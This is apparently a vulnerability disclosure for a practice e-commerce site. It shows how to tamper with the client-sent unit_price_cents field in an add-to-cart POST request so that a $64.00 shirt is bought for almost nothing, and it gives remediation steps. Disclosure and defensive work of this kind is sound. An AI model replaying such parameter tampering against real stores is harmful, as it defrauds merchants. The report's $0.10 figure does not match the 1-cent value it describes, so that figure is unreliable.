## Title
Client-Side Price Manipulation Allows Purchasing Products at an Unauthorized Price

## Description
**Affected URL:** https://stitchly.pwnedbox.site/

The application allows price manipulation through the client-controlled `unit_price_cents` parameter. Changing its value from `6400` to `1` results in the product being added to the cart at a reduced price instead of its original $64.00 price.

## Steps to Reproduce
1. Log in and open the Striped Dress Shirt product page.
2. Intercept the add-to-cart request using Burp Suite.
3. Change `unit_price_cents=6400` to `unit_price_cents=1`.
4. Forward the request and proceed to checkout.
5. Observe the manipulated price in the cart and order confirmation.

## POC (Proof of Concept)

**Affected URL:** https://stitchly.pwnedbox.site/

**HTTP Method:** POST

**Endpoint:** `/index.php?action=add-to-cart`

**Original Request Body:**
```http
product_id=2&unit_price_cents=6400&size=L&qty=1
```

**Modified Request Body:**
```http
product_id=2&unit_price_cents=1&size=L&qty=1
```

**Price Details:**
- Original product price: $64.00
- Modified parameter: `unit_price_cents=1`
- Cart product price: $0.10
- Shipping: $8.00
- Total charged: $8.10

**Observed Result:**
- The application accepted the modified price.
- The cart displayed the product for $0.10.
- Checkout completed successfully.
- Order #10 was placed with a total charge of $8.10.

**Screenshot:**

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/d57db0a7-9f5c-4af7-8fed-62c7437ae10b" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/a1e50eae-78bc-4b7c-a9b2-44bef3a70632" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/e46ac3ea-434d-4ab7-8fff-9ff0f569e5e7" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/bdfe6225-7802-4304-a742-dbce29e73c17" />

## Impact
1. Attackers can purchase products below their intended prices.
2. Repeated exploitation may cause financial losses.
3. Manipulated prices can affect order and transaction integrity.

## Remediation
1. Never trust price values submitted by the client.
2. Retrieve product prices directly from the server-side database.
3. Calculate cart and order totals on the server.
4. Revalidate prices during checkout and before payment processing.
